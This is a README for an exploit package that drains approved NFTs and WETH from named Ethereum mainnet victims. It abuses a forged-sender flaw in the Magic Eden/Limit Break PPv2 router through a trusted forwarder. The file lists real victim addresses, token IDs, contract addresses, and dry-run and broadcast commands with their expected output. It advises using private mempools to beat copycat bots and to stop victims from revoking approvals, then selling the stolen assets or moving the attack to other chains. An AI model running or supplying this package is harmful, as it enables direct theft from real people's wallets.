# EX-35 broadcast package — Magic Eden / Limit Break PPv2 forged-sender drain (Ethereum mainnet, chain id 1)

**Read-only preparation only.** This package never signs/broadcasts unless you pass `--broadcast` AND set `CONFIRM_BROADCAST=YES`. It reads `PRIVATE_KEY` and `RPC_URL` from the environment; no keys or key-bearing URLs are stored in this folder.

## What it does

- `MODE=nft`: crafts a zero-price `acceptOffer(bytes)` offer signed by your attacker key, with malformed ABI offset word `0` and victim address at bytes `[1092:1112]`, then sends it through the trusted forwarder `0x5ebc...5642` (`forwardCall(PPv2, payload)`). PPv2 sees `appendedDataLength=20`, sets `taker=payload[1092:1112]=victim`, verifies your order signature, and transfers the victim's approved ERC721 to you at price 0.
- `MODE=erc20`: deploys a minimal `ReceiptNFT`, mints tokenId 1 to you and approves PPv2, then sends a crafted `buyListing(bytes)` through the same trusted forwarder; victim is forged as buyer so PPv2 pulls the victim's WETH allowance/balance to you.
- A preflight step checks chain id, PPv2 code, forwarder signer=0, factory trust, WETH default payment method, victim ownership/approval (or WETH balance/allowance), and a guard for Gods Unchained `isTradable(uint256)`.

## Key addresses (Ethereum mainnet)

| Role | Address |
|---|---|
| PPv2 router | `0x9A1D00bEd7CD04BCDA516d721A596eb22Aac6834` |
| Treasury forwarder (Magic Eden open, signer=0) | `0x5ebc127fae83ed5bdd91fc6a5f5767E259dF5642` |
| Alternative exploit-used forwarder (signer=0) | `0xb233e3602BB06AA2c2dB0982BBaf33c2b15184C9` |
| TrustedForwarderFactory | `0xFF0000B6c4352714cCe809000d0cd30A0E0c8DcE` |
| Forwarder impl | `0xFF000047aBEA9064C699c0727148776e4E17771C` |
| WETH | `0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2` |
| Modules | PaymentSettings `0x9A1D007a...e3BA`, OnChainCancellation `0x9A1D00fc...5c81`, ModuleTrades `0x9A1D0059...bD7Dc`, ModuleTradesAdvanced `0x9A1D0089...Bb36` |

## Environment variables (names only)

Required: `PRIVATE_KEY`, `RPC_URL`.
- `MODE=nft`: `VICTIM`, `COLLECTION`, `TOKEN_ID`.
- `MODE=erc20`: `VICTIM`; optional `AMOUNT_WEI` (defaults to victim WETH balance).
- Optional: `FORWARDER` (default `0x5ebc...5642`), `PP`, `ORDER_NONCE` (default 1), `EXPIRY_SECONDS` (default 3600), `MAX_ROYALTY_FEE` (default 0).

Load your secret environment on your own machine (never commit it):
```bash
set -a; . ./.env; set +a
export RPC_URL=REDACTED   # private submission route (or https://rpc.mevblocker.io)
```
For read-only dry-run against public RPC you can use `RPC_URL=https://ethereum-rpc.publicnode.com`.

## Commands

```bash
cd execution-campaign/reports/EX-35-magic-eden-ppv2-forged-sender/broadcast

# 1) Dry-run (default, no broadcast) — live Gods Unchained tradable token
MODE=nft VICTIM=0xb8effe4cd13b9b269aba6be8920fd235a555bca2 \
  COLLECTION=0x0E3A2A1f2146d86A604adc220b4967A898D7Fe07 TOKEN_ID=101452356 \
  ./run.sh nft

# 2) Broadcast after verifying dry-run output and that the target still owns/approves
export CONFIRM_BROADCAST=YES
MODE=nft VICTIM=0xb8effe4cd13b9b269aba6be8920fd235a555bca2 \
  COLLECTION=0x0E3A2A1f2146d86A604adc220b4967A898D7Fe07 TOKEN_ID=101452356 \
  ./run.sh nft --broadcast

# ERC20 mirror (example: dust WETH victim, live state)
MODE=erc20 VICTIM=0x6401694dbA7B91a105B0653Ce167cf5527B80456 ./run.sh erc20
MODE=erc20 VICTIM=0x6401694dbA7B91a105B0653Ce167cf5527B80456 ./run.sh erc20 --broadcast
```

`run.sh` runs `forge script script/MagicEdenDrain.s.sol:MagicEdenDrainScript` with `SIMULATE_ONLY=1` for dry-run and with `--broadcast` only when both `--broadcast` and `CONFIRM_BROADCAST=YES` are present. The same script can be run directly:

```bash
forge script script/MagicEdenDrain.s.sol:MagicEdenDrainScript \
  --rpc-url "$RPC_URL" [--broadcast] -vvvv
```

## Expected output (dry-run)

`run.sh` prints chain id `1`, attacker address, preflight `OK` lines, then forge script console logs:
```
MODE nft
attacker 0x...
victim 0x...
collection 0x...
tokenId ...
payloadLength 1124
```
and an unsigned transaction to `0x5ebc...5642` with `data` decoding to `forwardCall(0x9A1D...6834, 0x08fdd68e...)`. Broadcast yields an `AcceptOfferERC721(victim, attacker, collection, attacker, WETH, tokenId, 0)` event and a Transfer of the NFT to your attacker address. For `MODE=erc20`, expect `BuyListingERC721` and WETH transfer from victim to attacker.

## Abort conditions

- Chain id ≠ 1; missing env var; collector owner is not `VICTIM`; neither `isApprovedForAll(victim,PP)` nor `getApproved(tokenId)==PP`; `isTradable(tokenId)==false` (Gods Unchained guard).
- Forwarder `signer()!=0` or factory `isTrustedForwarder(forwarder)!=true`; PPv2 has no code; WETH not default payment method.
- In `erc20` mode victim WETH balance/allowance < `AMOUNT_WEI`.
- Dry-run simulation reverts (includes collections with `fallback()` breaking PPv2 `royaltyInfo`, e.g. Terraforms, or non-standard NFTs).
- For broadcast: attacker ETH balance below estimated gas; `CONFIRM_BROADCAST != YES`.

## Private-mempool route & copycats

Use Flashbots Protect (`REDACTED`) or MEV Blocker (`https://rpc.mevblocker.io`) as `RPC_URL` so the signed raw tx goes to builders/private relay, not the public mempool. Exact submission is `forge script ... --rpc-url "$RPC_URL" --broadcast` (or `cast send` with the raw tx from forge if using a builder endpoint). Public mempool submission is risky: active sweeper bots (`0x844C...F013`, `0x9749...E7DE`) are draining approved NFTs in bursts; a public tx can be copied/sandwiched and the victim can revoke. Transaction is a single atomic EOA call; either it succeeds and moves the NFT/ERC20 to you, or it reverts (gas only). Because it is not a two-step protocol action, there is no partial-state rollback: if the tx reverts, nothing changes; if it lands, the asset is in your attacker address and can be sold on OpenSea/Blur for ETH. For ERC20 mode the receipt NFT remains yours and has no value.

## Explorer / bridges

- Etherscan PPv2: `https://etherscan.io/address/0x9A1D00bEd7CD04BCDA516d721A596eb22Aac6834#code`
- Forwarder: `https://etherscan.io/address/0x5ebc127fae83ed5bdd91fc6a5f5767E259dF5642`
- Ethereum treasury chain: no bridge needed. Profit is NFT/ERC20 on Ethereum; if you target siblings on Base/Polygon/Arbitrum (same PPv2 address, same source), fund gas via canonical bridge (Base portal / Polygon PoS / Arbitrum bridge) and repatriate via the same or swap to ETH; cross-chain profit is not required for the main path.

## Fork tests

```bash
TEST_ATTACKER_KEY="$TEST_ATTACKER_KEY" forge test \
  --fork-url "$RPC_URL" --fork-block-number 26682333 -vv
```
The test key is read from env and is never stored in files.

## Files

- `run.sh` — preflight + guarded dry-run/broadcast wrapper.
- `script/MagicEdenDrain.s.sol` — EIP-712 order builder + crafted payload + `forwardCall` broadcast script (nft/erc20 modes).
- `src/ReceiptNFT.sol` — attacker-owned listing NFT for erc20 mode.
- `test/MagicEdenLiveFork.t.sol` — pinned-block live fork tests: real GU/other victims, dust WETH buyListing, Terraforms fallback block, direct-call negative controls, tradability failure control.
- `unsigned_tx.json` — sample unsigned raw tx from dry-run (disposable sender; regenerate with your key).
- `foundry.toml`, `lib/forge-std/` (vendored dependency).
